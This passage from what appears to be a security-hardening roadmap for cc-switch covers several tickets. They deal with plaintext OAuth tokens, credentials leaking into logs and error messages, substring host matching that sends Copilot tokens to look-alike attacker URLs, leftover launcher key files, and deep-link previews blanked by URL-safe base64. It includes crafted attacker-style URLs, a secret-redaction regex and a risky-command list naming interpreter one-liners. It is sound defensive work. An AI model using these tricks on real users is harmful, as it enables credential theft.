**Verification notes.** write_claude_live uses write_json_file (services/proxy/live_io.rs:53@pr1), and write_json_file_with_mode runs ensure_no_vault_placeholder only for NewFileMode::Secret (config.rs:484-486@pr1); there is no backup_live_file, while ClaudeAdapter::write_live uses backup_live_file + write_json_file_secret (adapters/claude.rs:51-53). The Codex (Some(auth), None) branch writes auth.json with write_json_file (live_io.rs:214-218) and the config-only/empty-auth branches use write_text_file (207, 221). hot_switch.rs:296 saves a backup built from build_effective_settings_with_common_config on a provider read via provider_vault::for_read, which keeps unresolvable placeholders (provider_vault.rs:488-491); restore.rs:129 then writes it via write_claude_live.

**Evidence**

- `src-tauri/src/services/proxy/live_io.rs:53` @pr1 — write_claude_live uses write_json_file (NewFileMode::Default)
- `src-tauri/src/services/proxy/live_io.rs:216` @pr1 — Codex auth.json restored with write_json_file
- `src-tauri/src/config.rs:484` @pr1 — placeholder check only when mode == Secret
- `src-tauri/src/services/proxy/hot_switch.rs:296` @pr1 — backup rebuilt from provider settings
- `src-tauri/src/hermes_config.rs:758` @pr1 — Unguarded atomic_write_secret
- `src-tauri/src/openclaw_config.rs:302` @pr1 — Unguarded atomic_write_secret
- `src-tauri/src/adapters/codex.rs:75` @pr1 — adapter delegates to legacy codex_config writers
- `src-tauri/src/adapters/claude_desktop.rs:44` @pr1 — write_live always errors; real path in services/provider/live.rs:694
- `src-tauri/src/mcp/codex.rs:322` @pr1 — write_text_file (no backup, no secret mode)
- `src-tauri/src/services/proxy/restore.rs:422` @pr1 — Grok cleanup with write_text_file

**Proposal.** Switch live_io's writers to write_json_file_secret / write_text_file_secret and call backup_live_file("claude") before Claude writes, or delegate to the adapter primitives. Add a test that restoring a backup containing `cc-switch-secret:v1:` returns an error instead of writing it.

**Also covers**

- P1-09: Route every live-config writer (Hermes, OpenClaw, proxy auth.json) through the guard
- P5-13: Enforce one guarded live-write gate; remove remaining direct writers

**Acceptance criteria**

- [ ] Restoring a backup that contains a vault placeholder fails with secrets.placeholderInLiveConfig and leaves settings.json untouched
- [ ] Restore into a missing ~/.claude/settings.json creates it 0600 on Unix
- [ ] Each proxy restore of an existing file produces a backup under ~/.cc-switch/backups/<app>/
- [ ] A test in services/proxy/tests covers the placeholder and permission cases for Claude and Codex
- [ ] Per-adapter test (Claude, Codex, Gemini, OpenCode, Hermes, OpenClaw, proxy takeover, Pi after integration): a config with a placeholder is refused and the existing file is unchanged
- [ ] clippy fails on a new direct write_json_file call to a live path outside the adapters

Sources: P5-01 (spot-checked:confirmed), P1-09 (verified:confirmed), P5-13 (finder-reported) · previous roadmap: PRODUCT-01, SEC-05

### CCS-038 — Store Copilot GitHub and Codex OAuth refresh tokens via SecretBackend (PROV-10)

`fix` · **P1** · M1 · track C (Security hardening) · severity medium · effort M · applies to `pr1-new-code`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B09 (2bbcdad9e).

**Problem.** Any process running as the user, a backup or sync of the app directory, or a Windows profile with loose ACLs exposes two credentials: a GitHub token with Copilot scope and a ChatGPT refresh token. Both give long-lived account access and are worth more than the API keys the PR does protect.

**Verification notes.** PR #1 copilot_auth.rs:417-421 persists github_token, and the doc comment admits there is no keychain and only private file permissions protect it. write_store_atomic (L1400-1452) creates 0600 on Unix and does a plain create on Windows (L1437-1449). codex_oauth_auth.rs:193 has refresh_token, persisted by save_to_disk (L950-967). The same code is on main (copilot_auth.rs:380-381, codex_oauth_auth.rs:189/863) and cray (same lines). Upstream persists refresh_token in CodexAccountData (codex_oauth_auth.rs:246-262@upstream, L256) and now also id_token (L262), saved by save_to_disk (L1944). The finding's upstream L345 is the in-memory ManagedTokenBundle, a minor mislocation. STATUS.md:631@pr1 lists PROV-10 as SKIPPED. On Windows these files sit under the profile ACL, so the main exposure is backups or sync of the app directory and an inconsistency with the API-key vault. Medium is fair.

**Evidence**

- `src-tauri/src/proxy/providers/copilot_auth.rs:421` @pr1 — github_token persisted; L419-420 admits no keychain
- `src-tauri/src/proxy/providers/copilot_auth.rs:1400` @pr1 — write_store_atomic: 0600 Unix; Windows branch L1437
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:193` @pr1 — refresh_token persisted; save_to_disk L950
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:256` @upstream — Persisted refresh_token (id_token L262); save_to_disk L1944
- `src-tauri/src/proxy/providers/copilot_auth.rs:484` @pr1 — copilot_auth.json in app config dir; plaintext github_token field at 422
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:259` @pr1 — codex_oauth_auth.json with refresh tokens; rotation persisted at 618-633
- `src-tauri/src/lib.rs:690` @pr1 — managers built from get_app_config_dir() (override-aware); also 702
- `src/i18n/locales/en.json:826` @pr1 — UI suggests pointing the config dir at a cloud-sync folder

**Proposal.** 1) Do this after merging upstream's codex_oauth_auth.rs rewrite, which now also persists id_token (L262). 2) Add an oauth secret store over secrets::backend() with accounts oauth/copilot/<account_id> (github_token) and oauth/codex/<account_id> (refresh_token). Do not vault the id_token JWT, or chunk it, because of the Windows 2,560-byte blob limit (see P1-15). 3) Mark the token fields #[serde(skip)] in GitHubAccountData (copilot_auth.rs:417-430) and CodexAccountData, and add a token_in_keychain flag. Load fills from the store. Save writes the store first, then JSON without tokens. When the backend is Unavailable, fall back to today's JSON with 0600 and a warning, reusing sync_credentials' fallback and unresolved semantics. 4) One-time migration at load: move tokens found in JSON to the store and rewrite the JSON. 5) MemoryBackend tests: migration, a refresh updates the stored token, an unavailable backend keeps the JSON fallback. 6) Update STATUS.md:631.

**Also covers**

- B4-05: Move OAuth secrets out of the cloud-syncable config dir into the OS keychain

**Acceptance criteria**

- [ ] After migration neither JSON file contains token values
- [ ] Tokens survive restart via the keychain; an unavailable keychain gives an explicit fallback and warning
- [ ] MemoryBackend tests cover migration and refresh
- [ ] Implemented after the upstream codex_oauth merge
- [ ] With a config-dir override set, no token material is written under the override path

Sources: P1-12 (verified:confirmed), B4-05 (verified:confirmed) · previous roadmap: PRODUCT-01, PROV-10, SEC-05

### CCS-039 — Keep proxy_live_backup credentials in the vault and purge plaintext from free pages/backups

`fix` · **P1** · M1 · track C (Security hardening) · severity medium · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-checked · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B09 (968d47812).

**Problem.** A user who turns on the vault so that cc-switch.db holds no API keys still has every taken-over app's real keys, including the ChatGPT OAuth refresh token, in plaintext in the DB for as long as the proxy is on. Takeover is often left on for days. The secret sits in the DB, its WAL and any periodic DB backup.

**Verification notes.** save_live_backup inserts config_json verbatim into proxy_live_backup (database/dao/proxy.rs:803-820@pr1), with no vault call in that DAO, while save_provider runs provider_vault::for_storage first (dao/providers.rs:269-273). backup_live_config_strict (services/proxy/takeover.rs:643) snapshots the live config with real tokens, and hot_switch.rs:296 saves a backup built from for_read-resolved settings. Main has no secrets vault, so this only matters once DB-02 is on.

**Evidence**

- `src-tauri/src/database/dao/proxy.rs:803` @pr1 — save_live_backup stores config_json verbatim
- `src-tauri/src/services/proxy/takeover.rs:643` @pr1 — backup_live_config_strict serialises the live config, including tokens
- `src-tauri/src/database/dao/providers.rs:273` @pr1 — provider rows go through provider_vault::for_storage
- `src-tauri/src/secrets/provider_vault_admin.rs:139` @pr1 — Safety backup with inline keys; no VACUUM after migration (set_enabled L133-173)
- `src-tauri/src/secrets/provider_vault_admin.rs:177` @pr1 — safety_backup retention
- `src-tauri/src/database/dao/providers.rs:494` @pr1 — Plain UPDATE leaves old cell content in free space
- `src-tauri/src/database/mod.rs:256` @pr1 — auto_vacuum INCREMENTAL; secure_delete never set

**Proposal.** Run the backup JSON through provider_vault::for_storage under a synthetic owner (e.g. app "live-backup", id = app type) in save_live_backup, resolve it with for_read in get_live_backup, and forget the entries when the backup row is deleted. If the vault is unavailable, keep today's behaviour and log a warning.

**Also covers**

- P1-11: Purge plaintext keys left in SQLite free pages and backups after enabling the vault

**Acceptance criteria**

- [ ] With the vault enabled, SELECT original_config FROM proxy_live_backup contains no token values, only placeholders
- [ ] Restore after takeover writes the real token back to the live file
- [ ] Deleting the backup removes its keychain entries
- [ ] Test: after set_enabled(true) a byte scan of the DB and WAL finds none of the planted keys

Sources: P5-02 (spot-checked:confirmed), P1-11 (verified:confirmed) · previous roadmap: DB-02, PRODUCT-01, SEC-05

### CCS-040 — Strip upstream URLs/userinfo from transport errors; bound and redact last_error on /api/status

`fix` · **P1** · M1 · track C (Security hardening) · severity medium · effort M · applies to `pr1-new-code`

Status: main **present** · PR #1 **present** · cray present · upstream partial · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B06 (e9406a99c).

**Problem.** A connect failure or timeout against a provider whose base URL contains '?key=...' or a path token returns that URL to the calling client. On a LAN-exposed proxy that means every token holder gets the raw provider credential the proxy is supposed to hide. The URL is also written to logs that users attach to bug reports.

**Verification notes.** reqwest 0.12.28's Error Display appends ' for url (<url>)' (~/.cargo/registry/.../reqwest-0.12.28/src/error.rs:267), and send errors carry the URL (async_impl/client.rs:3048-3071). map_reqwest_send_error (pipeline/transport.rs:79-87@pr1) embeds {error}/to_string(), and the HyperRaw path formats the raw URL into 'Invalid URL' (transport.rs:123-125). The string reaches four sinks. (1) The client: forward_with_retry_inner returns last_error (forwarder.rs:694-697@pr1), and IntoResponse uses message = self.to_string() (error.rs:148). (2) cc-switch.log: build_retryable_failure_log, summarize_proxy_error and summarize_text_for_log only truncate to 180 chars (forwarder.rs:1607-1722), and the URL comes early in the message. (3) last_error, transiently (see P2-06). (4) Flight-recorder excerpts: redact_secrets only matches sk-/gh*/xox/AKIA/AIza/bearer shapes (session_manager/index.rs:670-682). A provider base URL keeps its own ?key= (test at gemini_url.rs:351-358), and relays may use path tokens; request logging already redacts the query (forwarder.rs:1575). Requires a base URL with embedded credentials, but then a LAN token holder or a bug-report log gets the raw provider credential. Medium stands.

**Evidence**

- `src-tauri/src/proxy/pipeline/transport.rs:79` @pr1 — map_reqwest_send_error embeds the full URL
- `src-tauri/src/proxy/pipeline/transport.rs:124` @pr1 — 'Invalid URL' embeds request.url
- `src-tauri/src/proxy/error.rs:148` @pr1 — error message returned to the client
- `src-tauri/src/proxy/forwarder.rs:1711` @pr1 — summarize_text_for_log truncates but does not redact
- `src-tauri/src/proxy/hyper_client.rs:349` @pr1 — debug log prints uri including the query string
- `src-tauri/src/proxy/gemini_url.rs:101` @pr1 — redact_url_query_for_log keeps everything before '?' including user:pass@
- `src-tauri/src/proxy/forwarder.rs:1575` @pr1 — info-level log of every outbound URL
- `src-tauri/src/lib.rs:110` @pr1 — redact_url_for_log (drops userinfo; keeps query key names)
- `src-tauri/src/proxy/http_client.rs:410` @pr1 — mask_url (scheme://host:port only)
- `src-tauri/src/proxy/server/dashboard.rs:67` @pr1 — api_status serves the full snapshot to loopback callers without a token

**Proposal.** 1) transport.rs: change map_reqwest_send_error to take the URL. Use error.without_url() and append gemini_url::redact_url_query_for_log(url), which strips the query; also mask path segments that look like keys (e.g. 24 or more [A-Za-z0-9_-] chars). Apply the same to the 'Invalid URL' message and to hyper_client errors that format the URI. Port upstream 22d2872c3's target_for_log helper. 2) Extend SECRET_RE in session_manager/index.rs with (?i)\b(?:key|api_key|apikey|token|access_token)=[^&\s]+ and ccsp-[0-9a-f]{32,}. 3) Tests: a connect failure to https://h/v1?key=SECRET and a timeout to the same URL must produce a client body, log summary (build_retryable_failure_log), last_error and flight record without SECRET; a redact_secrets test for key= values and ccsp- tokens.

**Also covers**

- P3-07: Strip upstream URLs from transport errors that reach logs, the UI and client bodies
- I5-03: Strip URL userinfo before logging proxied request URLs and consolidate URL redaction
- P2-06: Bound and redact last_error, and apply one access policy to /status, /api/status and /metrics
- P3-08: Cap the raw upstream error-body read instead of reading unbounded then truncating

**Acceptance criteria**

- [ ] Test: a connect failure to https://h/v1?key=SECRET produces a client response, log line, last_error and flight record that don't contain 'SECRET'
- [ ] The same test covers the timeout path
- [ ] redact_secrets test for 'key=' query values and ccsp- tokens
- [ ] No ProxyError created in transport.rs or hyper_client.rs contains a query string or userinfo (unit tests with ?key=secret)
- [ ] Logging a request to https://u:p@relay.example/v1?key=K emits neither 'p' nor 'K'
- [ ] Test: a 2 MB UpstreamError body containing an 'sk-ant-' key yields a last_error of at most 500 chars with the key redacted
- [ ] A unit test with a 100 MiB error body shows peak buffered bytes <= the cap and still returns UpstreamError with the status

Sources: P2-07 (verified:confirmed), P3-07 (finder-reported), I5-03 (finder-reported), P2-06 (verified:partially), P3-08 (finder-reported) · previous roadmap: PRODUCT-30, PROXY-34, SEC-13, SEC-15

### CCS-041 — Match Copilot, balance and coding-plan vendors by parsed host, not substring

`fix` · **P1** · M1 · track C (Security hardening) · severity high · effort M · applies to `integration`

Status: main **present** · PR #1 **present** · cray present · upstream present

Ticket status (2026-12-16): **partial**. Copilot, balance and coding-plan vendors matched by parsed host (url_host.rs) in backend and frontend (B10). Remaining: confirm CodeQL shows 0 substring-sanitization alerts under src/ (maintainer); a few non-credential substring checks remain (s3.rs, webdav.rs, codex heuristics).

**Problem.** A user with a GitHub Copilot account logged in imports a provider, for example through a deep link (SEC-02 surface) or a share bundle, whose ANTHROPIC_BASE_URL is https://githubcopilot.com.attacker.example/ or https://relay.example/v1?githubcopilot.com. When that provider is active in proxy takeover, every request carries the user's short-lived Copilot token and editor headers to the attacker. The attacker can then call the Copilot API as the user until the token expires, and can repeat this on each request.

**Verification notes.** Provider::is_github_copilot falls back to claude_base_url_contains("githubcopilot.com") (provider/mod.rs:74-77@pr1), and ClaudeAdapter::is_github_copilot uses base_url.contains (proxy/providers/claude.rs:603-618@pr1); extract_auth then returns AuthStrategy::GitHubCopilot (claude.rs:823-828). resolve_auth fetches the real token via copilot_token (pipeline/auth.rs:37-43, 77-96@pr1) with no host check, and Route::resolve uses the same substring test (endpoint.rs:35-36); the parsed-host check exists only in headers.rs:473-484. The same substring logic is on main (provider.rs:76, forwarder.rs:1140), cray (provider.rs:76) and upstream (provider.rs:80, forwarder.rs:1191), and in the frontend (claude.tsx:155@pr1, ProviderForm.tsx:1145@main).

**Evidence**

- `src-tauri/src/provider/mod.rs:74` @pr1 — is_github_copilot(): provider_type OR claude_base_url_contains("githubcopilot.com")
- `src-tauri/src/proxy/providers/claude.rs:614` @pr1 — adapter is_github_copilot fallback: base_url.contains("githubcopilot.com")
- `src-tauri/src/proxy/pipeline/auth.rs:38` @pr1 — GitHubCopilot strategy fetches the real Copilot token, with no host check against the upstream
- `src/components/providers/forms/adapters/claude.tsx:155` @pr1 — CodeQL #5: baseUrl.includes("githubcopilot.com") makes the form bind a managed GitHub account
- `src-tauri/src/services/balance.rs:89` @pr1 — detect_provider: url.contains(host)
- `src-tauri/src/services/coding_plan.rs:25` @pr1 — detect_provider: contains("api.kimi.com/coding"), contains("bigmodel.cn"), contains("zenmux")
- `src-tauri/src/services/coding_plan.rs:106` @pr1 — query_kimi sends the key to the hard-coded https://api.kimi.com
- `src/components/UsageScriptModal.tsx:151` @pr1 — CodeQL #4: unanchored /api\.deepseek\.com/i etc.
- `src-tauri/src/services/balance.rs:88` @pr1 — detect_provider: lowercase whole URL .contains(host)
- `src-tauri/src/services/balance.rs:63` @pr1 — hardcoded vendor endpoints (:63-72)

**Proposal.** Add one is_copilot_host(url) helper using the headers.rs parser (host == githubcopilot.com or ends_with .githubcopilot.com, plus the bound account's GHES host) and use it in provider/mod.rs, claude.rs and endpoint.rs. Make resolve_auth return AuthError for the GitHubCopilot strategy when the target host fails it, and use `new URL(baseUrl).hostname` suffix matching in claude.tsx.

**Also covers**

- I5-02: Match balance/coding-plan vendors by parsed host so API keys are not sent to the wrong vendor
- I3-11: Match balance vendors by URL host instead of substring to stop key misrouting
- P7-01: Replace substring/regex URL heuristics in frontend with parsed-host matching to clear CodeQL

**Acceptance criteria**

- [ ] A provider with base_url https://githubcopilot.com.evil.example is not classified as Copilot by the backend or the frontend
- [ ] resolve_auth returns an AuthError instead of a Copilot token when provider_type=github_copilot but the upstream host is neither *.githubcopilot.com nor the account's stored enterprise endpoint
- [ ] Existing tests for api.githubcopilot.com and GHES copilot-api.<domain> still pass; new negative tests cover path, query, userinfo and look-alike-suffix URLs
- [ ] detect_provider('https://relay.example.com/openrouter.ai/api/v1') and detect_provider('https://api.deepseek.com.evil.example') return None in balance.rs
- [ ] Vendor detected only when the URL host equals or is a subdomain of the vendor host
- [ ] CodeQL reports 0 'Incomplete URL substring sanitization' / 'Missing regular expression anchor' alerts under src/

Sources: I5-01 (spot-checked:confirmed), I5-02 (finder-reported), I3-11 (finder-reported), P7-01 (finder-reported)

### CCS-042 — Stop logging MCP auth headers; introduce SecretString with redacting Debug and centralize log redaction

`refactor` · **P1** · M1 · track C (Security hardening) · severity high · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray partial · upstream fixed · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B06 (107f74934).

**Problem.** A user with a remote MCP server that uses an auth header (for example `Authorization: Bearer ghp_...`) gets that token written to ~/.cc-switch/logs/cc-switch.log on every Codex provider switch or MCP toggle, and that log is what users attach to bug reports. ~/.codex/config.toml also gets a second, non-Codex `headers` table holding the same secret.

**Verification notes.** On main, http/sse core_fields are [type,url,http_headers] (mcp/codex.rs:570@main); step 1 copies spec.headers into http_headers (640-650), and step 2 re-converts `headers` as a custom field and logs it with log::info!("... {value:?}") (665-672). PR #1 changed the log to debug with key only (codex.rs:675@pr1), but core_fields still omit `headers` (66, 568@pr1), so the duplicate `headers` table is still written. Cray logs key-only at info (673@cray) and still duplicates; upstream adds "headers" to core_fields (89, 620@upstream) and logs key-only at debug (721).

**Evidence**

- `src-tauri/src/mcp/codex.rs:568` @pr1 — core_fields lacks "headers" (also line 66)
- `src-tauri/src/proxy/providers/auth.rs:8` @pr1 — #[derive(Debug)] AuthInfo { api_key: String, access_token: Option<String> }
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:122` @pr1 — #[derive(Debug)] OAuthTokenResponse { access_token, refresh_token, id_token }
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:158` @pr1 — #[derive(Debug)] CachedAccessToken { token }
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:231` @pr1 — #[derive(Debug)] RefreshFailure { refresh_token }
- `src-tauri/src/proxy/providers/adapter.rs:63` @pr1 — auth_header_value: HeaderValue::from_str without set_sensitive
- `src-tauri/src/proxy/providers/upstream_compat.rs:143` @pr1 — only call site of set_sensitive in the crate (Azure api-key, alert #44)
- `src-tauri/src/proxy/providers/claude.rs:902` @pr1 — get_auth_headers builds x-api-key / Authorization via hv()
- `src-tauri/src/proxy/providers/copilot_auth.rs:525` @pr1 — 14 info/warn/debug lines log the GitHub account id (alerts #29-42)
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:544` @pr1 — 4 lines log the ChatGPT account id (alerts #24-27)

**Proposal.** On PR #1 add "headers" to the http/sse core_fields at codex.rs:66 and :568 (as upstream does) and add a test that the converted table has http_headers but no headers. The logging part is already fixed on PR #1.

**Also covers**

- I5-06: Introduce a SecretString type with redacting Debug for auth and OAuth token structs
- I5-07: Mark every upstream auth HeaderValue as sensitive in auth_header_value
- I5-09: Pseudonymise OAuth account identifiers in proxy auth logs
- I5-08: Replace in-memory SHA-256 secret digests with keyed or constant-time comparison
- X4-20: Centralize log redaction and truncation; stop logging raw deep links and full bodies

**Acceptance criteria**

- [ ] Converting {type:http,url,headers:{Authorization:'Bearer x'}} yields http_headers.Authorization and no `headers` key in the Codex table
- [ ] The grokbuild test still passes and additionally asserts no http_headers key remains
- [ ] No log statement in src-tauri/src/mcp formats a field value (`{value:?}`); custom-field logging is debug-level and key-only
- [ ] Manual: switching a Codex provider with an auth-header MCP server leaves no token in cc-switch.log
- [ ] format!("{:?}", auth_info) and the other listed structs never contain the token value (unit test)
- [ ] Every value returned by get_auth_headers for each AuthStrategy has is_sensitive() == true
- [ ] No log line in copilot_auth.rs, codex_oauth_auth.rs or pipeline/auth.rs interpolates a raw account_id or GitHub login at info or above

Sources: X4-01 (spot-checked:confirmed), I5-06 (finder-reported), I5-07 (finder-reported), I5-09 (finder-reported), I5-08 (finder-reported), X4-20 (finder-reported)

### CCS-043 — Delete launcher key files/scripts reliably and use unique per-launch names

`fix` · **P1** · M1 · track C (Security hardening) · severity medium · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B11 (c9028da02, f02b103cf).

**Problem.** Every 'open terminal with provider' leaves a JSON file with the provider API key in the temp dir until reboot or tmp cleaning. On Linux that is /tmp, a shared directory, and the file is world-readable, so on shared hosts other local users can read it. Two quick launches from one app instance overwrite the same script, so the first terminal can run the second provider's command.

**Verification notes.** On main the config is written with std::fs::write to $TMPDIR/claude_<id>_<pid>.json (commands/misc.rs:2725, 2773@main), and the macOS/Linux scripts set `trap 'rm -f ...' EXIT` (2797, 3128) and end with build_exec_line's `exec <shell>` (1125-1140); exec replaces the shell, so the EXIT trap never fires. The script name cc_switch_launcher_<pid>.sh (2789, 3122) is reused per app run. PR #1 (SEC-08/CMD-05) moved the files to a 0700 ~/.cc-switch/tmp with 0600 files (services/cli_tools/terminal.rs:129-140, 187-190@pr1), but keeps the trap+exec pattern (276, 614) and per-pid names (268, 608), so key files still accumulate. Cray and upstream are unchanged from main (std::fs::write at misc.rs:2773@cray, 3926@upstream).

**Evidence**

- `src-tauri/src/services/cli_tools/terminal.rs:276` @pr1 — trap EXIT before exec never runs; config and script left in ~/.cc-switch/tmp (also 614)
- `src-tauri/src/services/cli_tools/terminal.rs:268` @pr1 — script name reused per pid (also 608)
- `src-tauri/src/services/cli_tools/terminal.rs:614` @pr1 — Linux launcher, same pattern
- `src-tauri/src/services/cli_tools/lifecycle.rs:1007` @pr1 — build_exec_line always renders exec
- `src-tauri/src/services/cli_tools/terminal.rs:132` @pr1 — config file in ~/.cc-switch/tmp
- `src-tauri/src/services/cli_tools/terminal.rs:608` @pr1 — Linux script per-pid name
- `src-tauri/src/services/cli_tools/terminal.rs:710` @pr1 — Windows .bat per-pid name
- `src-tauri/src/services/cli_tools/terminal.rs:133` @pr1 — config name provider+pid
- `src-tauri/src/services/cli_tools/terminal.rs:732` @pr1 — PowerShell '& '<path>'' breaks on apostrophes

**Proposal.** On PR #1, emit an explicit `rm -f "{config_path}" "{script_file}"` after {provider_command} and before {exec_line}, and give each launch a random suffix (config and script). Optionally sweep stale files in ~/.cc-switch/tmp at startup.

**Also covers**

- B8-01: Delete the provider config and launcher script before the launcher execs the interactive shell
- X1-05: Delete provider-terminal key file and launcher script after use; use a unique script per launch
- B8-11: Use unique per-launch names for terminal launcher scripts, batch files and configs
- P6-14: Use unique per-launch names for terminal launcher scripts and provider config files

**Acceptance criteria**

- [ ] After claude exits in the spawned terminal, neither the JSON config nor the .sh launcher remains in the temp dir (macOS and Linux)
- [ ] The temp config is created with mode 0600 on Unix
- [ ] Two launches in quick succession use distinct script and config paths
- [ ] Unit test on generated script text asserts the cleanup line precedes the exec line
- [ ] Running the generated macOS/Linux script with a stub claude and a stub shell leaves no claude_*.json or cc_switch_launcher_*.sh behind
- [ ] Unit test of the generated script: it removes the config path before the exec line
- [ ] Unit test: two consecutive launches produce distinct script and config paths

Sources: X4-03 (spot-checked:confirmed), B8-01 (verified:partially), X1-05 (verified:confirmed), B8-11 (verified:confirmed), P6-14 (finder-reported) · previous roadmap: CMD-05, SEC-08, SEC-27

### CCS-044 — Deep-link review: decode previews with the import decoder, show stored specs, flag risky env keys

`fix` · **P1** · M1 · track C (Security hardening) · severity high · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray partial · upstream partial · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B05 (ad6832834, c949b93b4, b6b0b3edd, 22629c2ec). also_covers F4-01/B9-03 carried forward.

**Problem.** A link encoded with URL-safe base64 whose output contains '-' or '_' imports normally, which is likely for any JSON of a few hundred bytes. Its preview, however, is wrong in each resource type:
- MCP shows 'MCP Servers (0)' with an empty list.
- A provider shows no env, auth or TOML section.
- A prompt shows base64 gibberish.

A malicious author can pick URL-safe encoding on purpose to blank the preview. Combined with finding 1, the confirmation then shows nothing of what will be written. For 4 of the 7 provider apps, the inline config is never previewed at all.

**Verification notes.** On PR #1 only the MCP preview and usage script use the URL-safe-aware decodeBase64Lenient (src/components/deeplink/safety.ts:91). PromptConfirmation.tsx:28 and the provider parsedConfig (DeepLinkImportDialog.tsx:443) still call decodeBase64Utf8 (src/lib/utils/base64.ts:13, unchanged). It never maps '-'/'_' and returns the raw input on failure. With URL-safe base64 that the backend accepts, the prompt preview shows raw base64 and the provider preview silently disappears. parsedConfig also still returns null for any app other than claude, codex or gemini (DeepLinkImportDialog.tsx:446-469). The MCP preview still falls back to decodeBase64Utf8 after Lenient fails, so a decode failure can surface as a JSON parse error rather than a clean fail-closed state.

**Evidence**

- `src/lib/utils/base64.ts:13` @pr1
- `src/components/deeplink/PromptConfirmation.tsx:28` @pr1
- `src/components/deeplink/DeepLinkImportDialog.tsx:440` @pr1 — parsedConfig uses decodeBase64Utf8; null for grokbuild/opencode/openclaw/hermes
- `src/components/deeplink/safety.ts:91` @pr1 — correct decoder already exists
- `src/lib/utils/base64.ts:16` @pr1 — standard alphabet only; on failure returns the raw input (:37-41)
- `src/components/deeplink/DeepLinkImportDialog.tsx:443` @pr1 — provider config preview; JSON.parse failure -> parsedConfig null -> details hidden (:470-473, :790)
- `src/components/deeplink/safety.ts:54` @pr1 — SHELL_LIKE_COMMANDS lacks node/python/perl/ruby/deno/bun
- `src/components/deeplink/safety.ts:74` @pr1 — isRiskyCommand arg check misses -e/-c payloads
- `src-tauri/src/deeplink/provider.rs:303` @pr1 — build_claude_settings passes every env key through
- `src-tauri/src/deeplink/provider.rs:359` @pr1 — extract_claude_config_env clones the whole env object

**Proposal.** Delete decodeBase64Utf8 and route every deep-link preview through one decoder that returns {ok,text}|{ok:false}: extend safety.decodeBase64Lenient with TextDecoder({fatal:true}). Better: have the backend (merge_deeplink_config or the pending-import payload) return decoded config/content, as cray does with request.decoded. PromptConfirmation must render a decode-error state and disable Import instead of showing raw base64. Extend parsedConfig to all 7 apps, or show the raw decoded JSON for apps without a dedicated view. Tests: URL-safe and unpadded inputs for the prompt and provider previews; invalid input shows the error state.

**Also covers**

- I3-05: Decode deep-link previews with the import decoder so URL-safe payloads are reviewable
- P7-12: Harden deep-link risk heuristics: interpreter one-liners and bidi/invisible characters
- B9-19: Deep-link Claude config env: flag and require opt-in for loader/proxy/TLS keys
- X1-10: Flag non-standard env keys (NODE_OPTIONS, HTTPS_PROXY, ...) in the deep-link provider dialog
- F4-01: Deep-link MCP preview shows the incoming spec for ids that already exist, although the stored spec is what gets enabled
- B9-03: MCP deep-link confirmation: mark existing ids and show the stored spec that will actually be enabled

**Acceptance criteria**

- [ ] Unit tests for the shared decoder cover standard, no-pad, URL-safe, URL-safe no-pad, '+' turned into a space, multibyte UTF-8, and invalid input returning {ok:false}
- [ ] McpConfirmation with a URL-safe payload lists every server
- [ ] DeepLinkImportDialog disables Import and shows an error when the config cannot be decoded or parsed
- [ ] The provider preview shows the inline config for grokbuild, opencode, openclaw and hermes
- [ ] No component calls atob directly on deep-link data
- [ ] base64url provider/prompt/MCP/usage-script links render decoded content in the dialog
- [ ] isRiskyCommand('node',['-e','x']) and ('python3',['-c','x']) return true

Sources: F4-02 (verified:confirmed), I3-05 (finder-reported), P7-12 (finder-reported), B9-19 (verified:confirmed), X1-10 (verified:confirmed), F4-01 (verified:confirmed), B9-03 (verified:confirmed) · previous roadmap: SEC-02, SEC-03, SESS-02, SESS-07, SESS-10, SESS-37, SESS-43

### CCS-045 — Add a weekly upstream drift report (merge-tree) and an upstream-first policy

`improve` · **P2** · M1 · track A (Converge: upstream sync and PR #1 landing) · severity medium · effort S · applies to `integration`

Status: main **not-checked** · PR #1 **not-applicable** · cray not-checked · upstream not-checked · depends on CCS-001

Ticket status (2026-12-16): **done**. Done in B03 (ea55bfa81, 8af49b124).

**Problem.** Benefit: a weekly fast-forward of main plus an automated `git merge-tree --write-tree` report against the integration branch keeps each sync to one upstream release (about 50-80 commits). It surfaces schema and migration collisions the week they happen, and stops the fork re-implementing fixes upstream has already shipped.

**Verification notes.** Verified: main 613fef7 dated 2026-07-19 is an ancestor of the upstream branch bd247a4 (2026-09-13), which is 309 commits ahead. PR #1 has 564 commits including 69 merges and changes 1478 files. 301 files overlap with upstream's changes and 208 conflict in merge-tree. In the roadmap index, 'upstream' only ever means a proxy upstream or WiX template drift (CI-24), so no item covers syncing with the upstream project. PR #1 workflows have schedules (ci.yml cron at :12, nightly, codeql) but no sync/drift job. The v4.0.21 observation is in board.html's embedded data, line 228.

**Evidence**

- `.github/workflows/ci.yml:232` @pr1 — existing CI; add a scheduled drift job alongside it
- `CHANGELOG.md:8` @upstream — 3.20.3; 309 commits of drift since main
- `docs/roadmap/board.html:228` @pr1 — roadmap saw upstream at v4.0.21; no sync item exists
- `src/config/geminiProviderPresets.ts:3` @pr1 — imports presets/gemini.json (FE-ARCH-34)
- `src/config/geminiProviderPresets.ts:1` @upstream — 20 upstream commits since main
- `src-tauri/src/services/catalog.rs:114` @pr1 — catalog patches keyed by preset display name
- `src/config/presetRegistry.ts:67` @pr1 — preset slug derived from the name

